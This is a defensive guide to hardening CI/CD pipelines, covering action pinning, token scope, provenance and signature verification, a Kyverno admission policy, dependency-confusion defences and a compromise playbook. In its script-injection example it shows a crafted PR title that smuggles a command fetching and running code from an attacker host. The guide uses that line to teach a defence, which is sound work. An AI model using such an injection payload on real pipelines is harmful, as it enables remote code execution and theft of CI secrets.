# CI Hardening and Verification Gates

Freshness: verify against current CI platform, policy engine and signing tool documentation; last reviewed 2026-12.

## 1. CI threat checklist
| Threat | Control | Check |
|---|---|---|
| Untrusted PR code runs with secrets | Unprivileged trigger for PR builds; secrets only in protected environments | Grep workflows for privileged triggers that check out PR head |
| Mutable third-party action | Pin by full commit SHA | Lint step rejects `uses:` lines without a 40-hex SHA (excluding local `./` actions) |
| Over-privileged workflow token | Default `contents: read`; per-job elevation | Repository or organisation default set to read-only |
| Long-lived cloud keys in CI | OIDC federation with claim-restricted trust | No cloud access keys stored as CI secrets |
| Script injection from event data | Never interpolate untrusted event fields (PR title, branch name, issue body) directly into shell; pass via environment variables and quote | Search for `${{ github.event.` inside `run:` blocks |
| Persistent self-hosted runner | Ephemeral runners, one job each; not attached to public repos | Runner group configuration |
| Cache poisoning | Separate caches for untrusted and release builds; release builds do not restore caches written by PR jobs | Cache key scheme reviewed |
| Release from unreviewed code | Release only from protected tags or branches with required review | Environment protection rules |
| Workflow file tampering | Code owners on workflow directory; required review | Code owners file present |
| Artifact replaced after build | Sign by digest; verify at deploy | Deploy job and admission policy verify |

### Script injection example
Unsafe:
```yaml
- run: |
    echo "Title: ${{ github.event.pull_request.title }}"
```
A crafted title such as `"; curl attacker | sh; #` executes. Safe:
```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: |
    printf 'Title: %s\n' "$PR_TITLE"
```

### Splitting privileged follow-up work
When a PR needs a privileged follow-up (posting a comment, uploading coverage to a protected service), run the unprivileged build on `pull_request`, upload results as an artifact, and process them in a separate `workflow_run`-triggered job that treats the artifact as untrusted data: never execute it, validate its format and size, and use only the minimal write scope.

## 2. Provenance generation and verification
- Use the build platform's native provenance generation (for example GitHub artifact attestations via the `actions/attest` action, which current GitHub documentation uses for provenance and SBOM attestations, or a reusable isolated generator workflow) so build steps cannot forge the statement.
- Required job permissions for keyless attestation on GitHub: `id-token: write`, `attestations: write`, `contents: read`, plus `packages: write` when pushing the attestation to the container registry.
- Verification command (GitHub CLI):
```bash
gh attestation verify "oci://ghcr.io/example-org/app@sha256:<digest>" --owner example-org
```
- Policy should check: source repository equals the expected repository; source ref is a protected branch or release tag; builder identity is the expected workflow; the artifact digest matches the subject.

## 3. Admission policy example (Kyverno)
Rejects pods whose images from the internal registry are not signed by the release workflow. Kyverno 1.18 made the CEL-based `ImageValidatingPolicy` (`policies.kyverno.io/v1`) stable and deprecated the legacy `ClusterPolicy` `verifyImages` rules; this example uses the newer type and is illustrative (validate with `kyverno apply` or a test cluster before enforcing):
```yaml
apiVersion: policies.kyverno.io/v1
kind: ImageValidatingPolicy
metadata:
  name: verify-release-signatures
spec:
  validationActions: [Deny]
  matchConstraints:
    resourceRules:
      - apiGroups: [""]
        apiVersions: [v1]
        operations: [CREATE, UPDATE]
        resources: [pods]
  matchImageReferences:
    - glob: "registry.example.com/*"
  attestors:
    - name: release
      cosign:
        keyless:
          identities:
            - issuer: "https://token.actions.githubusercontent.com"
              subjectRegExp: '^https://github\.com/example-org/app/\.github/workflows/release\.yml@refs/tags/v.*$'
  validationConfigurations:
    mutateDigest: true
    verifyDigest: true
    required: true
  validations:
    - expression: >-
        images.containers.map(image, verifyImageSignatures(image, [attestors.release])).all(e, e > 0)
      message: "images must be signed by the release workflow"
```
Clusters still on Kyverno releases before 1.14 only have the legacy `ClusterPolicy` with `verifyImages` and `attestors[].entries[].keyless.{subject,issuer}`; versions from 1.13 accept a per-rule `failureAction: Enforce`, older ones use `spec.validationFailureAction`. Test with: (a) a signed release image (admitted), (b) an unsigned image (rejected), (c) an image signed from a non-release workflow (rejected). Exempt only system namespaces explicitly. Kyverno's 1.18 documentation plans removal of `ClusterPolicy` in 1.20, so treat legacy policies as a migration item rather than a long-term configuration, and re-check the current Kyverno documentation before relying on either type.

## 4. Pinning lint
Simple check that every remote action reference uses a SHA:
```bash
grep -RhoE 'uses:\s*[^ ]+' .github/workflows \
  | grep -vE 'uses:\s*\./' \
  | grep -vE "@[0-9a-f]{40}[\"']?(\s|$)" \
  && { echo "Unpinned actions found"; exit 1; } || echo "All actions pinned"
```
Reusable workflows (`org/repo/.github/workflows/x.yml@ref`) should also be pinned by SHA.

## 5. Dependency resolution hardening
| Ecosystem | Locked install | Integrity | Confusion defence |
|---|---|---|---|
| npm | `npm ci` | `integrity` field in lockfile | Scoped packages with `@scope:registry` |
| Python | `pip install --require-hashes -r requirements.txt` or `uv sync --locked` / `poetry sync` with a checked lock | Hashes per file | Single index via proxy; avoid `--extra-index-url` mixing public and private |
| Go | `go mod download` with committed `go.sum` | `go.sum` plus checksum database | Module path tied to repository domain; set `GOPRIVATE` for internal modules |
| Maven/Gradle | Dependency locking and verification metadata | Checksum or signature verification file | Repository order and content filtering in the proxy |
| Cargo | `cargo build --locked` | `Cargo.lock` checksums | Alternate registry configuration for internal crates |
| Containers | `FROM image@sha256:...` | Digest | Allowed-registry admission policy |

Python note: `--extra-index-url` lets pip choose the highest version across indexes, which enables dependency confusion; route all resolution through one proxy that serves both internal and mirrored public packages.

## 6. Upstream compromise playbook
1. Identify exposure: query SBOMs and lockfiles for the affected package and versions across all repositories and deployed artifacts.
2. Determine execution: did the malicious version run in CI (install scripts) or production? CI execution means CI secrets reachable by that job must be considered exposed.
3. Contain: pin to a known-good version or remove; block the bad versions at the proxy; rotate exposed CI and runtime credentials (see `secrets-management`).
4. Rebuild from clean runners and redeploy; invalidate caches containing the bad package.
5. Hunt: look for persistence and exfiltration indicators named in the advisory across build logs, network egress logs and cloud audit logs.
6. Record and improve: what control would have stopped it (install-script blocking, cooldown period before adopting new releases, egress restrictions on runners)?

## 7. Maturity roadmap
| Stage | Controls |
|---|---|
| Foundation | Branch protection, required review, lockfiles, read-only default tokens, secret scanning |
| Integrity | SHA pinning, OIDC federation, SBOM per artifact, signed images |
| Provenance | Platform-generated signed provenance, deploy-time verification |
| Hardened | Admission enforcement, ephemeral isolated runners, hermetic builds, reproducible builds for key artifacts, two-person release |

## 8. Supply chain posture assessment
Assess each release artifact and report a status per row with evidence.

| Area | Evidence required | Fails when |
|---|---|---|
| SBOM | SPDX or CycloneDX document generated from the shipped artifact, with the minimum fields per component (supplier, name, version, other unique identifiers such as purl, dependency relationship, SBOM author and timestamp) | Missing, generated from source manifests only, or components lack versions or identifiers |
| Provenance | Signed provenance from the build platform naming the source revision, builder and entry point; SLSA build level stated | Unsigned, self-asserted by build steps, or not verified at deploy |
| Signing | Artifact signed by digest; verification policy pins the expected identity and issuer | Signature present but never verified |
| Vulnerability status | Each known vulnerability in SBOM components has a VEX-style status: not affected (with justification), affected (with action), fixed, or under investigation | A finding is suppressed without a recorded status |
| Reachability | For not-affected claims, evidence that the vulnerable code is absent, not in the execution path, or not controllable by an attacker | Claim rests on assumption |

- **Should:** Fail closed on uncertain exploitability: when reachability or applicability cannot be shown, treat the component as affected (or under investigation with a deadline) for gating and prioritisation, never as not affected.
- **Should:** Re-assess when the SBOM changes, when a new advisory lands for a listed component and before each release.
